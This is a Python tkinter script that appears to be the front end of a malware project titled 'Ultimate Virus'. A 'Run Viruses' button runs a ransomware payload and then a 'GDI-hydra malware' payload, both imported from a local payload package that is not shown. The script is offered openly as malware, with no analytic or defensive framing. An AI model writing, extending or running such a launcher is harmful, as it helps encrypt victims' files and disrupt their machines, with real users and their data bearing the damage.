import tkinter as tk

from payload.GDI.GDI import GDI
from payload.ransomware.ransomware import Ransomware

Ransomware_payload = Ransomware()

def main():
  global root, button

  root = tk.Tk()
  root.title("Ultimate Virus")
  root.geometry("600x400")

  button = tk.Button(root, font=("Consolas", 16), relief="raised", cursor="hand2", text="Run Viruses", command=runViruses)
  label = tk.Label(root, text="", font=("Consolas", 16))

  label.pack()
  button.pack(pady=125)

  root.mainloop()

def runViruses():
  button.config(state=tk.DISABLED, text="Viruses Running...", relief="sunken")

  runRansomware()
  runGDI()

def runRansomware():
  button.config(text="Running ransomware...")

  Ransomware_payload.run()

def runGDI():
  button.config(text="Running GDI-hydra malware...")

  GDI_payload = GDI()
  GDI_payload.run()

if __name__ == "__main__":
  main()